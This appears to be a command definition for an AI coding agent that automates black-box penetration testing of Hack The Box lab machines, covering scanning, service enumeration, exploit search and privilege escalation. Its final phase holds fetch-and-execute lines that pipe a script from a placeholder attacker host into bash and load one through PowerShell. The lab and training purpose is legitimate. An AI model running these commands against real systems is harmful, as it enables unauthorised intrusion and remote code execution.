---
name: blackbox
description: |
  Full automated black-box penetration testing methodology for HTB machines.
  Runs all phases: setup verification, reconnaissance, enumeration, vulnerability identification, and exploitation guidance.
  Use this command when starting a new HTB machine challenge.
argument-hint: "<target-ip> [--skip-setup] [--output-dir <path>]"
allowed-tools:
  - Bash
  - Read
  - Write
  - Glob
  - Grep
  - WebFetch
  - WebSearch
  - TodoWrite
---

# Full Black-Box Penetration Test

## Overview
This command executes a complete automated penetration testing methodology against a target HTB machine. It follows the standard pentest phases: Reconnaissance → Enumeration → Exploitation → Privilege Escalation.

## Prerequisites
- nmap installed and accessible
- gobuster or feroxbuster for web fuzzing
- nikto for web vulnerability scanning
- crackmapexec for Windows/AD enumeration
- hydra for credential attacks
- curl/wget for file transfers

## Execution Flow

### Phase 1: Environment Setup
First, verify all required tools are installed:

```bash
# Check core tools
which nmap gobuster nikto crackmapexec hydra
```

If tools are missing, inform the user and suggest installation commands.

### Phase 2: Initial Reconnaissance
Run comprehensive port scanning:

```bash
# Quick scan for common ports
nmap -sC -sV -oN nmap_initial.txt <TARGET>

# Full TCP port scan (run in background)
nmap -p- -T4 -oN nmap_full.txt <TARGET>

# UDP scan for top ports
sudo nmap -sU --top-ports 20 -oN nmap_udp.txt <TARGET>
```

### Phase 3: Service Enumeration
Based on discovered ports, run targeted enumeration:

**For HTTP/HTTPS (80, 443, 8080):**
```bash
# Directory fuzzing
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -o gobuster.txt

# Vulnerability scan
nikto -h http://<TARGET> -o nikto.txt
```

**For SMB (445):**
```bash
# Share enumeration
crackmapexec smb <TARGET> --shares
smbclient -L //<TARGET> -N
```

**For SSH (22):**
```bash
# Banner grab and version check
nc -nv <TARGET> 22
```

**For DNS (53):**
```bash
# Zone transfer attempt
dig axfr @<TARGET> <DOMAIN>
```

### Phase 4: Vulnerability Identification
Based on enumeration results:
1. Search for known exploits using searchsploit
2. Check for default credentials
3. Identify misconfigurations
4. Look for information disclosure

```bash
searchsploit <service_name> <version>
```

### Phase 5: Exploitation Guidance
Based on findings, suggest:
1. Exploit modules (Metasploit or manual)
2. Credential attacks if login forms found
3. File upload vulnerabilities
4. Command injection vectors

### Phase 6: Post-Exploitation / Privilege Escalation
Once initial access is obtained, run:
```bash
# Linux
curl http://<ATTACKER>/linpeas.sh | bash

# Windows
iex(new-object net.webclient).downloadstring('http://<ATTACKER>/winpeas.exe')
```

## Output Format
Create a structured findings file:

```markdown
# HTB Machine: <TARGET>

## Open Ports
| Port | Service | Version |
|------|---------|---------|

## Web Findings
- Directories discovered:
- Vulnerabilities found:

## Credentials Found
- Username:
- Password:

## Attack Vectors
1.
2.

## Flags
- User:
- Root:
```

## State File
Save progress to `.claude/blackbox-htb.local.md` for session persistence.

## Error Handling
- If nmap fails, check if running as root for SYN scans
- If wordlists not found, suggest alternatives or download
- If target unreachable, verify VPN connection to HTB

## Integration
This command orchestrates the following sub-commands:
- `/bb-recon` for reconnaissance
- `/bb-enum` for service enumeration
- `/bb-web` for web testing
- `/bb-ad` for Active Directory
- `/bb-privesc` for privilege escalation
